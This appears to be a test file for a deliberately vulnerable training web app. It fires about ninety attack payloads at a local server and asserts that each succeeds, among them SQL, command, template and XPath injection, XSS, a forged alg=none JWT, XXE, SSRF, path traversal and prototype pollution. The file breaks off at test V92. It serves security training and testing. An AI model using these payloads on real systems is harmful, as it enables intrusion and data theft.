const assert = require('node:assert');
const http = require('node:http');
const fs = require('node:fs');
const path = require('node:path');
const { seedDatabase } = require('./seed');
const { closeDb } = require('./db');
const app = require('./server');

const PORT = 3099;
const BASE = `http://127.0.0.1:${PORT}`;

function b64url(obj) {
  return Buffer.from(JSON.stringify(obj))
    .toString('base64')
    .replace(/=/g, '')
    .replace(/\+/g, '-')
    .replace(/\//g, '_');
}

async function req(method, urlPath, { body, headers = {}, cookie } = {}) {
  const h = { ...headers };
  if (cookie) h['Cookie'] = cookie;
  let payload = body;
  if (body && typeof body === 'object' && !(body instanceof FormData)) {
    if (!h['Content-Type']) h['Content-Type'] = 'application/json';
    payload = h['Content-Type'] === 'application/x-www-form-urlencoded'
      ? new URLSearchParams(body).toString()
      : JSON.stringify(body);
  }
  const res = await fetch(`${BASE}${urlPath}`, { method, headers: h, body: payload, redirect: 'manual' });
  const text = await res.text();
  let json = null;
  try {
    json = JSON.parse(text);
  } catch {
    // not json
  }
  return { status: res.status, headers: res.headers, text, json };
}

async function loginAs(email, password) {
  const r = await req('POST', '/api/auth/login', { body: { email, password } });
  assert.strictEqual(r.status, 200, `Login failed for ${email}: ${r.text}`);
  const setCookie = r.headers.get('set-cookie') || '';
  const sidMatch = setCookie.match(/nexora_sid=([^;]+)/);
  return {
    token: r.json.token,
    cookie: sidMatch ? `nexora_sid=${sidMatch[1]}` : '',
    setCookie,
    user: r.json.user,
  };
}

async function runTests() {
  seedDatabase(true);

  const server = await new Promise((resolve) => {
    const s = app.listen(PORT, '127.0.0.1', () => resolve(s));
  });

  const results = [];
  const pass = (id, name) => {
    results.push({ id, name, ok: true });
  };

  try {
    const alice = await loginAs('alice.morgan@acme-retail.test', 'AlicePass123');
    const bob = await loginAs('bob.kim@summit-ops.test', 'BobPass123');
    const support = await loginAs('support@nexora-corp.local', 'Support#2026');
    const admin = await loginAs('admin@nexora-corp.local', 'Admin@Nexora2026!');

    // V01: SQLi in product search
    let r = await req('GET', "/api/products?q=' OR '1'='1");
    assert.strictEqual(r.status, 200);
    assert(r.json.products.length >= 8);
    pass('V01', 'SQLi in product search');

    // V02: SQLi in identifier-based lookup
    r = await req('GET', '/api/products/detail?id=1 OR 1=1');
    assert.strictEqual(r.status, 200);
    assert(r.json.product && r.json.product.id === 1);
    pass('V02', 'SQLi in product detail lookup');

    // V03: Auth SQLi
    r = await req('POST', '/api/auth/login', { body: { email: "' OR 1=1--", password: 'x' } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.user.role, 'admin');
    pass('V03', 'Authentication SQLi');

    // V04: Boolean-based Blind SQLi
    const rTrue = await req('GET', "/api/users/check-handle?username=admin' AND '1'='1");
    const rFalse = await req('GET', "/api/users/check-handle?username=admin' AND '1'='2");
    assert.strictEqual(rTrue.json.available, false);
    assert.strictEqual(rFalse.json.available, true);
    pass('V04', 'Boolean-based Blind SQLi');

    // V05: NoSQL-style injection
    r = await req('POST', '/api/services/partners/search', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { filter: { tier: { $ne: 'public' } } },
    });
    assert(r.json.results.some((p) => p.partnerSecret));
    pass('V05', 'NoSQL-style injection in partner search');

    // V06: Command injection (safe simulator)
    r = await req('POST', '/api/admin/diagnostics/ping', {
      headers: { Authorization: `Bearer ${support.token}` },
      body: { host: '127.0.0.1; id; env' },
    });
    assert(r.json.output.includes('uid=1001(nexora-app-svc)'));
    assert(r.json.output.includes('SIMULATED_SECRET_KEY'));
    pass('V06', 'Command injection in diagnostics simulator');

    // V07: SSTI in report rendering
    r = await req('POST', '/api/documents/render-report', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { title: 'Test', template: 'Result={{7*7}} Key={{app.internalKey}}' },
    });
    assert(r.json.renderedOutput.includes('Result=49 Key=nx_tpl_secret_7712'));
    pass('V07', 'SSTI in report renderer');

    // V08: LDAP injection
    r = await req('GET', `/api/users/directory?q=${encodeURIComponent('*)(objectClass=*))')}`, {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert(r.json.results.some((e) => e.visibility === 'restricted'));
    pass('V08', 'LDAP injection in directory search');

    // V09: XPath injection
    r = await req('GET', `/api/documents/catalog-search?code=${encodeURIComponent("' or '1'='1")}`, {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert(r.json.results.some((i) => i.status === 'restricted'));
    pass('V09', 'XPath injection in compliance catalog');

    // V10: Reflected XSS
    r = await req('GET', `/api/products/printable?q=${encodeURIComponent('<script>alert(1)</script>')}`);
    assert(r.text.includes('<script>alert(1)</script>'));
    pass('V10', 'Reflected XSS in printable catalog');

    // V11: Stored XSS in product review
    r = await req('POST', '/api/products/1/reviews', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { rating: 5, comment: '<img src=x onerror=alert(1)>' },
    });
    assert.strictEqual(r.status, 201);
    const revCheck = await req('GET', '/api/products/1');
    assert(revCheck.json.reviews.some((rv) => rv.comment.includes('<img src=x onerror=alert(1)>')));
    pass('V11', 'Stored XSS in product reviews');

    // V12: Stored XSS in user profile bio
    r = await req('PUT', '/api/users/profile', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { bio: '<svg onload=alert(1)>' },
    });
    assert(r.json.user.bio.includes('<svg onload=alert(1)>'));
    pass('V12', 'Stored XSS in user profile');

    // V13: DOM XSS (verified in Layout.jsx source)
    const layoutSrc = fs.readFileSync(path.join(__dirname, '..', 'frontend', 'src', 'components', 'Layout.jsx'), 'utf8');
    assert(layoutSrc.includes("params.get('notice')") && layoutSrc.includes('noticeRef.current.innerHTML = notice'));
    pass('V13', 'DOM-based XSS in notice banner');

    // V14: IDOR in order viewing (Alice views Bob's order #3)
    r = await req('GET', '/api/orders/3', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.order.user_id, 4);
    pass('V14', 'IDOR in order viewing');

    // V15: IDOR in invoice download
    r = await req('GET', '/api/orders/3/invoice', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.text.includes('NX-2026-1003'));
    pass('V15', 'IDOR in invoice download');

    // V16: BOLA in user addresses
    r = await req('GET', '/api/users/4/addresses', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.addresses.length > 0);
    pass('V16', 'BOLA in user addresses');

    // V17: BFLA in admin user status
    r = await req('PATCH', '/api/admin/users/4/status', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { account_status: 'suspended' },
    });
    assert.strictEqual(r.status, 200);
    await req('PATCH', '/api/admin/users/4/status', {
      headers: { Authorization: `Bearer ${admin.token}` },
      body: { account_status: 'active' },
    });
    pass('V17', 'BFLA in admin user status');

    // V18: Horizontal privilege escalation
    r = await req('PUT', '/api/users/4/profile', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { job_title: 'Updated By Alice' },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.user.job_title, 'Updated By Alice');
    pass('V18', 'Horizontal privilege escalation');

    // V19: Vertical privilege escalation
    r = await req('PATCH', '/api/users/4/role', {
      headers: { Authorization: `Bearer ${bob.token}` },
      body: { role: 'admin' },
    });
    assert.strictEqual(r.status, 200);
    await req('PATCH', '/api/users/4/role', {
      headers: { Authorization: `Bearer ${admin.token}` },
      body: { role: 'customer' },
    });
    pass('V19', 'Vertical privilege escalation');

    // V20: Forced browsing of audit logs
    r = await req('GET', '/api/admin/audit-logs', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.logs.length > 0);
    pass('V20', 'Forced browsing of audit logs');

    // V21: Mass assignment in profile update
    r = await req('PUT', '/api/users/profile', {
      headers: { Authorization: `Bearer ${bob.token}` },
      body: { credit_balance: 9999 },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.user.credit_balance, 9999);
    pass('V21', 'Mass assignment in profile update');

    // V22: Client-side-only authorization (refund header)
    r = await req('POST', '/api/orders/3/refund', {
      headers: { Authorization: `Bearer ${bob.token}`, 'X-User-Role': 'admin' },
      body: { approvedByRole: 'admin' },
    });
    assert.strictEqual(r.status, 200);
    pass('V22', 'Client-side-only authorization in refund');

    // V23: Username enumeration
    const enum1 = await req('POST', '/api/auth/login', { body: { email: 'nonexistent@test.local', password: 'x' } });
    const enum2 = await req('POST', '/api/auth/login', { body: { email: 'alice.morgan@acme-retail.test', password: 'wrong' } });
    assert(enum1.json.error !== enum2.json.error);
    pass('V23', 'Username enumeration');

    // V24: Weak password reset token
    await req('POST', '/api/auth/forgot-password', { body: { email: 'bob.kim@summit-ops.test' } });
    const predictableCode = String(1000 + ((4 * 137) % 9000));
    r = await req('POST', '/api/auth/reset-password', {
      body: { email: 'bob.kim@summit-ops.test', token: predictableCode, newPassword: '1' },
    });
    assert.strictEqual(r.status, 200);
    pass('V24', 'Weak predictable password reset token');

    // V30: Weak password policy (verified above with '1')
    pass('V30', 'Weak password policy');

    // V25: Session fixation
    const fixedSid = 'fixed-session-id-123456';
    r = await req('POST', '/api/auth/login', {
      body: { email: 'alice.morgan@acme-retail.test', password: 'AlicePass123', sessionId: fixedSid },
    });
    assert.strictEqual(r.json.sessionId, fixedSid);
    pass('V25', 'Session fixation');

    // V26: Improper session invalidation after logout
    await req('POST', '/api/auth/logout', { cookie: alice.cookie });
    r = await req('GET', '/api/auth/me', { cookie: alice.cookie });
    assert.strictEqual(r.status, 200);
    pass('V26', 'Improper session invalidation after logout');

    // V27: Weak session cookie configuration
    assert(!alice.setCookie.toLowerCase().includes('httponly'));
    pass('V27', 'Weak session cookie configuration');

    // V28: JWT alg=none bypass
    const forgedJwt = `${b64url({ alg: 'none', typ: 'JWT' })}.${b64url({ userId: 1, role: 'admin', email: 'admin@nexora-corp.local' })}.`;
    r = await req('GET', '/api/admin/stats', { headers: { Authorization: `Bearer ${forgedJwt}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.stats.totalUsers >= 4);
    pass('V28', 'JWT alg=none signature bypass');

    // V29: Unauthenticated admin export endpoint
    r = await req('GET', '/api/admin/export-users');
    assert.strictEqual(r.status, 200);
    assert(r.json.users.some((u) => u.api_key));
    pass('V29', 'Unauthenticated access on export-users');

    // V31: SSRF in url-preview (isolated local target)
    r = await req('POST', '/api/services/url-preview', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { url: `${BASE}/internal-api/secrets` },
    });
    assert.strictEqual(r.status, 200);
    assert(r.json.preview.includes('nx_int_settlement_884120'));
    pass('V31', 'SSRF to isolated internal service');

    // V32: XXE in XML import (isolated synthetic fixture)
    r = await req('POST', '/api/documents/import-xml', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: {
        xml: '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "fixture://company-secrets.xml"> ]><invoice><vendor>&xxe;</vendor></invoice>',
      },
    });
    assert(r.json.parsed.vendor.includes('NEXORA-INTERNAL-PARTNER-PIN-7741'));
    pass('V32', 'XXE in XML import');

    // V33: Path traversal in document download (confined to fixtures/uploads)
    r = await req('GET', '/api/documents/download?file=../fixtures/mock-config.ini', {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert.strictEqual(r.status, 200);
    assert(r.text.includes('nx_fixture_partner_99281a'));
    pass('V33', 'Path traversal in document download');

    // V34: LFI in template preview (confined to fixtures/uploads)
    r = await req('GET', '/api/documents/preview?template=../uploads/internal-audit-draft.txt', {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert.strictEqual(r.status, 200);
    assert(r.json.content.includes('CONFIDENTIAL - Internal Audit Draft'));
    pass('V34', 'LFI in template preview');

    // V35: Unsafe file upload validation (.html upload)
    const fd = new FormData();
    fd.append('file', new Blob(['<h1>Uploaded HTML</h1>'], { type: 'text/html' }), 'test-note.html');
    fd.append('title', 'Test HTML');
    r = await req('POST', '/api/documents/upload', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: fd,
    });
    assert.strictEqual(r.status, 201);
    assert(r.json.url.endsWith('.html'));
    pass('V35', 'Unsafe file upload validation');

    // V36: Open redirect
    r = await req('GET', '/api/auth/sso-redirect?next=https://example.org/phish');
    assert.strictEqual(r.status, 302);
    assert.strictEqual(r.headers.get('location'), 'https://example.org/phish');
    pass('V36', 'Open redirect');

    // V37: Unsafe deserialization (isolated sandbox)
    r = await req('POST', '/api/services/import-workspace', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { payload: JSON.stringify({ theme: '$$NX_EVAL$$:internalServiceKey' }) },
    });
    assert.strictEqual(r.json.config.theme, 'nx_deser_sandbox_9901');
    pass('V37', 'Unsafe deserialization in workspace import');

    // V38: CSRF on email-change
    r = await req('POST', '/api/users/email-change', {
      cookie: alice.cookie,
      headers: { 'Content-Type': 'application/x-www-form-urlencoded', Origin: 'http://evil.example' },
      body: { email: 'alice.csrf@acme-retail.test' },
    });
    assert.strictEqual(r.status, 200);
    pass('V38', 'CSRF in email-change');

    // V39: Weak CORS policy
    r = await req('GET', '/api/users/me/api-key', {
      headers: { Authorization: `Bearer ${alice.token}`, Origin: 'https://untrusted.example' },
    });
    assert.strictEqual(r.headers.get('access-control-allow-origin'), 'https://untrusted.example');
    assert.strictEqual(r.headers.get('access-control-allow-credentials'), 'true');
    pass('V39', 'Weak CORS policy on API key endpoint');

    // V40: Clickjacking (missing X-Frame-Options / CSP frame-ancestors)
    r = await req('GET', '/');
    assert(!r.headers.get('x-frame-options'));
    pass('V40', 'Missing clickjacking frame protections');

    // V41: Insecure HTTP method handling (PUT bypasses admin role check on /settings)
    r = await req('PUT', '/api/admin/settings', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { key: 'maintenance_mode', value: 'true' },
    });
    assert.strictEqual(r.status, 200);
    pass('V41', 'Insecure HTTP method handling on settings');

    // V42: Price manipulation
    r = await req('POST', '/api/cart/checkout', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: {
        items: [{ productId: 1, quantity: 1, unitPrice: 0.01 }],
        shippingAddress: '450 Market St',
        paymentVerified: true,
      },
    });
    assert.strictEqual(r.status, 201);
    assert.strictEqual(r.json.order.total_amount, 0.01);
    pass('V42', 'Price manipulation in checkout');

    // V43: Quantity manipulation (negative quantity)
    r = await req('POST', '/api/cart/checkout', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: {
        items: [
          { productId: 1, quantity: 1 },
          { productId: 3, quantity: -2 },
        ],
        shippingAddress: '450 Market St',
      },
    });
    assert.strictEqual(r.status, 201);
    assert(r.json.order.total_amount < 0);
    pass('V43', 'Negative quantity manipulation in checkout');

    // V44: Coupon stacking abuse
    r = await req('POST', '/api/cart/checkout', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: {
        items: [{ productId: 1, quantity: 1 }],
        coupons: ['VIP50', 'VIP50'],
        shippingAddress: '450 Market St',
      },
    });
    assert.strictEqual(r.status, 201);
    assert.strictEqual(r.json.order.total_amount, 0);
    pass('V44', 'Coupon stacking abuse');

    // V45: Payment workflow bypass
    r = await req('POST', '/api/cart/checkout', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: {
        items: [{ productId: 1, quantity: 1 }],
        shippingAddress: '450 Market St',
        paymentVerified: true,
      },
    });
    assert.strictEqual(r.status, 201);
    assert.strictEqual(r.json.order.payment_status, 'paid');
    pass('V45', 'Payment workflow bypass');

    // V46: Unauthorized order status modification
    r = await req('PATCH', '/api/orders/4/status', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { status: 'delivered' },
    });
    assert.strictEqual(r.status, 200);
    pass('V46', 'Unauthorized order status modification');

    // V47: Prototype pollution in controlled VM
    r = await req('POST', '/api/services/merge-preferences', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: JSON.parse('{"__proto__": {"isAdmin": true, "debugMode": true}}'),
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.prototypeCheck.isAdmin, true);
    pass('V47', 'Prototype pollution in preference merge');

    // V48: Insecure postMessage origin validation (verified in Layout.jsx)
    assert(layoutSrc.includes("addEventListener('message'") && !layoutSrc.includes('event.origin'));
    pass('V48', 'Insecure postMessage origin validation');

    // V49: Excessive data exposure in reviews API
    r = await req('GET', '/api/products/1');
    assert(r.json.reviews[0].password_hash && r.json.reviews[0].api_key);
    pass('V49', 'Excessive data exposure in reviews API');

    // V50: Missing rate limiting (multiple rapid failed logins allowed without 429)
    for (let i = 0; i < 6; i++) {
      const rl = await req('POST', '/api/auth/login', {
        body: { email: 'alice.morgan@acme-retail.test', password: 'wrong' },
      });
      assert.notStrictEqual(rl.status, 429);
    }
    pass('V50', 'Missing rate limiting on login');

    // --- V51-V100 ---
    const crypto = require('node:crypto');

    // V51: Weak unsalted hashes in legacy export
    r = await req('GET', '/api/v1/users/export', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.users[0].password_hash.length === 64);
    pass('V51', 'Weak unsalted hashes in legacy v1 export');

    // V52: Predictable HMAC-less billing token
    const forgedBillingTok = Buffer.from('1:1').toString('base64');
    r = await req('GET', `/api/subscriptions/invoice-link?token=${forgedBillingTok}`, { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.billingAccount.id, 1);
    pass('V52', 'Predictable HMAC-less billing token');

    // V53: Missing Cache-Control: no-store on billing history
    r = await req('GET', '/api/subscriptions/billing-history', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert(r.headers.get('cache-control').includes('public'));
    pass('V53', 'Missing Cache-Control: no-store on billing history');

    // V54: Deprecated API v1 customer listing without manager role
    r = await req('GET', '/api/v1/customers', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.customers.length >= 10);
    pass('V54', 'Deprecated API v1 customer listing exposure');

    // V55: Deprecated API v1 passwordless login
    r = await req('POST', '/api/v1/auth/legacy-login', { body: { userId: 1 } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.user.role, 'admin');
    pass('V55', 'Deprecated API v1 passwordless login');

    // V56: Component & build version disclosure
    r = await req('GET', '/api/system/build-info');
    assert.strictEqual(r.status, 200);
    assert(r.json.dependencies.express);
    pass('V56', 'Build & dependency version disclosure');

    // V57: Audit log injection via ticket subject
    r = await req('POST', '/api/support/tickets', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { subject: 'Test\nADMIN_LOGIN_SUCCESS', description: 'Ticket body' },
    });
    assert.strictEqual(r.status, 201);
    const auditAfterTicket = await req('GET', '/api/admin/audit-logs', { headers: { Authorization: `Bearer ${admin.token}` } });
    assert(auditAfterTicket.json.logs.some((l) => l.details.includes('\nADMIN_LOGIN_SUCCESS')));
    pass('V57', 'Audit log injection');

    // V58: Missing audit logging on role change
    const logsBefore = (await req('GET', '/api/admin/audit-logs', { headers: { Authorization: `Bearer ${admin.token}` } })).json.logs.length;
    await req('PATCH', '/api/users/4/role', { headers: { Authorization: `Bearer ${admin.token}` }, body: { role: 'customer' } });
    const logsAfter = (await req('GET', '/api/admin/audit-logs', { headers: { Authorization: `Bearer ${admin.token}` } })).json.logs.length;
    assert.strictEqual(logsBefore, logsAfter);
    pass('V58', 'Missing audit logging on role change');

    // V59: Exposed synthetic config backup
    r = await req('GET', '/api/system/config.bak');
    assert.strictEqual(r.status, 200);
    assert(r.text.includes('JWT_SIGNING_SECRET'));
    pass('V59', 'Exposed synthetic config backup');

    // V60: Directory listing on /public-archive
    r = await req('GET', '/public-archive');
    assert.strictEqual(r.status, 200);
    assert(r.text.includes('Index of /public-archive/'));
    pass('V60', 'Directory listing on /public-archive');

    // V61: Verbose stack trace disclosure
    r = await req('GET', '/api/reports/export?format=bad', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 500);
    assert(r.json.stack && r.json.module);
    pass('V61', 'Verbose stack trace disclosure');

    // V62: Header reflection on /api/system/echo
    r = await req('GET', '/api/system/echo', { headers: { Authorization: 'Bearer secret-probe' } });
    assert.strictEqual(r.json.headers.authorization, 'Bearer secret-probe');
    pass('V62', 'HTTP header reflection on echo endpoint');

    // V63: HPP in order search
    r = await req('GET', '/api/orders/search?status=paid&status=delivered', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.json.statusFilter, 'delivered');
    pass('V63', 'HTTP Parameter Pollution in order search');

    // V64: Header parameter injection in report download
    r = await req('GET', `/api/reports/download?filename=${encodeURIComponent('rpt.txt; filename*=UTF-8\'\'evil.html')}`, {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert(r.headers.get('content-disposition').includes('evil.html'));
    pass('V64', 'Header parameter injection in report download');

    // V65: BOPLA in employee update
    r = await req('PATCH', '/api/employees/3', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { salary_band: 'L10', clearance_level: 'executive' },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.employee.salary_band, 'L10');
    pass('V65', 'BOPLA in employee property update');

    // V66: BOLA in supplier purchase orders
    r = await req('GET', '/api/inventory/purchase-orders/1', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.purchaseOrder.supplier_api_token);
    pass('V66', 'BOLA in supplier purchase orders');

    // V67: BFLA in warehouse stock adjustment
    r = await req('POST', '/api/inventory/adjust', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { productId: 1, delta: 5, reason: 'Unauth adjust' },
    });
    assert.strictEqual(r.status, 200);
    pass('V67', 'BFLA in warehouse stock adjustment');

    // V68: IDOR in subscription invoices
    r = await req('GET', '/api/subscriptions/invoices/2', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.invoice.user_id, 4);
    pass('V68', 'IDOR in subscription invoices');

    // V69: BFLA in approval workflow
    r = await req('POST', '/api/employees/approvals/1/decide', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { decision: 'approved' },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.status, 'approved');
    pass('V69', 'BFLA in approval workflow decision');

    // V70: GraphQL sensitive employee & supplier field exposure
    r = await req('POST', '/api/services/graphql', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { query: '{ employees { full_name salary_band ssn_last4 } suppliers { name api_token } }' },
    });
    assert(r.json.data.employees[0].ssn_last4 && r.json.data.suppliers[0].api_token);
    pass('V70', 'GraphQL sensitive field exposure');

    // V71: Subscription entitlement bypass
    r = await req('POST', '/api/subscriptions/upgrade', {
      headers: { Authorization: `Bearer ${bob.token}` },
      body: { planSlug: 'enterprise', billingCycle: 'trial_bypass' },
    });
    assert.strictEqual(r.status, 201);
    assert.strictEqual(r.json.subscription.amount_paid, 0);
    pass('V71', 'Subscription entitlement bypass');

    // V72: Subscription cancellation credit abuse
    const c1 = await req('POST', '/api/subscriptions/cancel', { headers: { Authorization: `Bearer ${alice.token}` } });
    const c2 = await req('POST', '/api/subscriptions/cancel', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert(c2.json.creditBalance > c1.json.creditBalance);
    pass('V72', 'Subscription cancellation repeated credit abuse');

    // V73: Inventory over-reservation
    await req('POST', '/api/inventory/reserve', { headers: { Authorization: `Bearer ${alice.token}` }, body: { productId: 9, quantity: 15 } });
    r = await req('POST', '/api/inventory/reserve', { headers: { Authorization: `Bearer ${bob.token}` }, body: { productId: 9, quantity: 15 } });
    assert.strictEqual(r.status, 200);
    assert(r.json.reserved_stock > r.json.stock);
    pass('V73', 'Inventory over-reservation logic flaw');

    // V74: Coupon minimum-order eligibility bypass (VIP50 has min_order_amount=500, accepted without cart total check)
    r = await req('POST', '/api/cart/apply-coupon', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { code: 'VIP50' },
    });
    assert.strictEqual(r.status, 200);
    pass('V74', 'Coupon minimum-order eligibility bypass');

    // V75: Unauthorized invoice total modification
    r = await req('PATCH', '/api/orders/1/invoice-notes', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { overrideTotal: 1.0 },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.order.total_amount, 1.0);
    pass('V75', 'Unauthorized invoice total modification');

    // V76: Unrestricted bulk report generation
    r = await req('POST', '/api/reports/generate-bulk', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { rows: 25000 },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.generatedCount, 25000);
    pass('V76', 'Unrestricted bulk report generation');

    // V77: Missing pagination limit ceiling on v1 orders
    r = await req('GET', '/api/v1/orders?limit=99999', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.count >= 20);
    pass('V77', 'Missing pagination limit ceiling on v1 orders');

    // V78: Weak predictable remember-me cookie
    r = await req('POST', '/api/auth/login', {
      body: { email: 'claire.ross@vanguard-bio.test', password: 'ClairePass123', rememberMe: true },
    });
    const remMatch = (r.headers.get('set-cookie') || '').match(/nexora_remember=([^;]+)/);
    assert(remMatch && Buffer.from(decodeURIComponent(remMatch[1]), 'base64').toString('utf8').includes('claire.ross'));
    pass('V78', 'Weak predictable remember-me cookie');

    // V79: Weak MFA verification bypass
    r = await req('POST', '/api/auth/mfa-verify', {
      headers: { Authorization: `Bearer ${alice.token}`, 'X-MFA-Verified': '1' },
      body: { mfaCode: '999999' },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.mfaVerified, true);
    pass('V79', 'Weak MFA verification bypass');

    // V80: Password change without current password
    r = await req('PUT', '/api/users/account/credentials', {
      headers: { Authorization: `Bearer ${bob.token}` },
      body: { newPassword: 'TempBobPassword!' },
    });
    assert.strictEqual(r.status, 200);
    pass('V80', 'Password change without current password');

    // V81: Lockout bypass via X-Forwarded-For spoofing
    for (let i = 0; i < 3; i++) {
      await req('POST', '/api/auth/v2-login', {
        headers: { 'X-Forwarded-For': '198.51.100.10' },
        body: { email: 'claire.ross@vanguard-bio.test', password: 'wrong' },
      });
    }
    const locked = await req('POST', '/api/auth/v2-login', {
      headers: { 'X-Forwarded-For': '198.51.100.10' },
      body: { email: 'claire.ross@vanguard-bio.test', password: 'ClairePass123' },
    });
    assert.strictEqual(locked.status, 429);
    const bypassed = await req('POST', '/api/auth/v2-login', {
      headers: { 'X-Forwarded-For': '198.51.100.11' },
      body: { email: 'claire.ross@vanguard-bio.test', password: 'ClairePass123' },
    });
    assert.strictEqual(bypassed.status, 200);
    pass('V81', 'Lockout bypass via X-Forwarded-For spoofing');

    // V82: Webhook signature verification bypass when header omitted
    r = await req('POST', '/api/services/webhooks/callback', { body: { event: 'invoice.paid' } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.accepted, true);
    pass('V82', 'Webhook signature verification bypass');

    // V83: Unsafe consumption of partner feed
    r = await req('POST', '/api/services/sync-partner-feed', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { feedUrl: `${BASE}/internal-api/partner-feed` },
    });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.synced, 1);
    pass('V83', 'Unsafe consumption of partner feed');

    // V84: Blind/status-based SSRF in webhook test
    r = await req('POST', '/api/services/webhooks/test', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { targetUrl: `${BASE}/internal-api/metadata` },
    });
    assert.strictEqual(r.json.reachable, true);
    assert.strictEqual(r.json.status, 200);
    pass('V84', 'Blind/status-based SSRF in webhook test');

    // V85: Second-order SQLi via stored department
    await req('PUT', '/api/users/profile', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { department: "' OR '1'='1" },
    });
    r = await req('GET', '/api/reports/department-summary', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert(r.json.members.length >= 14);
    pass('V85', 'Second-order SQL injection in department report');

    // V86: ORDER BY SQLi in order sort
    r = await req('GET', `/api/orders/sort?orderBy=${encodeURIComponent('(SELECT CASE WHEN (1=1) THEN id ELSE total_amount END)')}`, {
      headers: { Authorization: `Bearer ${alice.token}` },
    });
    assert.strictEqual(r.status, 200);
    pass('V86', 'ORDER BY SQL injection in order sort');

    // V87: Stored XSS in support ticket description
    r = await req('POST', '/api/support/tickets', {
      headers: { Authorization: `Bearer ${alice.token}` },
      body: { subject: 'Help', description: '<img src=x onerror=alert("TicketXSS")>' },
    });
    assert(r.json.ticket.description.includes('<img src=x onerror=alert("TicketXSS")>'));
    pass('V87', 'Stored XSS in support ticket description');

    // V88: Stored XSS in document title
    const fd2 = new FormData();
    fd2.append('file', new Blob(['hello'], { type: 'text/plain' }), 'xss.txt');
    fd2.append('title', '<svg onload=alert("DocXSS")>');
    r = await req('POST', '/api/documents/upload', { headers: { Authorization: `Bearer ${alice.token}` }, body: fd2 });
    assert(r.json.document.title.includes('<svg onload=alert("DocXSS")>'));
    pass('V88', 'Stored XSS in document title');

    // V89: IDOR in support ticket viewing
    r = await req('GET', '/api/support/tickets/2', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.ticket.user_id, 4);
    pass('V89', 'IDOR in support ticket viewing');

    // V90: IDOR in notification viewing
    r = await req('GET', '/api/notifications/3', { headers: { Authorization: `Bearer ${alice.token}` } });
    assert.strictEqual(r.status, 200);
    assert.strictEqual(r.json.notification.user_id, 4);
    pass('V90', 'IDOR in notification viewing');

    // V91: Middleware role bypass via X-Original-URL
    r = await req('GET', '/api/admin/stats', {
      headers: { Authorization: `Bearer ${alice.token}`, 'X-Original-URL': '/api/health' },
    });
    assert.strictEqual(r.status, 200);
    pass('V91', 'Middleware role bypass via X-Original-URL');

    // V92: JWT kid header path lookup weakness
